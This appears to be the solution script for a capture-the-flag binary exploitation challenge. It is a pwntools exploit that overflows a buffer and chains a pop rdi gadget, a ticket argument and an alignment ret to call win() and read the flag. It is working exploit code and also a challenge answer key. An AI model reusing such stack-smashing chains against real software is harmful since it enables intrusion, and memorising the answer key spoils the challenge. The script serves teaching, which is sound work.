#!/usr/bin/env python3
"""Solution for pwn-easy-pop-rdi ("Authoriser").

`win(ticket)` only prints the flag when its argument is 0xdeadbeefcafe. The
return address is not the only thing on the stack you can overwrite — on
x86-64 the first argument travels in RDI, so the chain is:

    padding | pop rdi; ret | 0xdeadbeefcafe | ret | win

* `pop rdi; ret` takes the next 8 bytes off the stack into RDI, then returns;
* the extra `ret` keeps the 16-byte alignment `fopen` needs (same wrinkle as
  the first challenge — it does not go away);
* `win` is entered with RDI already correct, so it never sees a bogus ticket.

The gadget is shipped in the binary as the symbol `pop_rdi_ret`, so this is
about the calling convention and not about hunting gadgets.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8106]
"""
import argparse
import pathlib
import re
import sys

from pwn import ELF, ROP, context, p64, remote

ROOT = pathlib.Path(__file__).resolve().parent.parent
context.log_level = "error"
FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
TICKET = 0xDEADBEEFCAFE


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8106)
    ap.add_argument("--binary", default=str(ROOT / "dist" / "poprdi"))
    args = ap.parse_args()

    elf = ELF(args.binary, checksec=False)
    win = elf.symbols["win"]
    pop_rdi = elf.symbols["pop_rdi_ret"]
    ret = ROP(elf).find_gadget(["ret"])[0]
    print(f"[*] win      @ {win:#x}")
    print(f"[*] pop rdi  @ {pop_rdi:#x}   (argument goes in rdi)")
    print(f"[*] ticket   = {TICKET:#x}")
    print("[*] offset to saved RIP = 72")

    payload = b"A" * 72 + p64(pop_rdi) + p64(TICKET) + p64(ret) + p64(win)
    io = remote(args.host, args.port)
    io.recvuntil(b"ticket:")
    io.send(payload)
    out = io.recvrepeat(1.5).decode("latin-1", "replace")
    io.close()
    print(out.strip())

    m = FLAG_RE.search(out)
    if not m:
        print("[-] ticket was not accepted")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
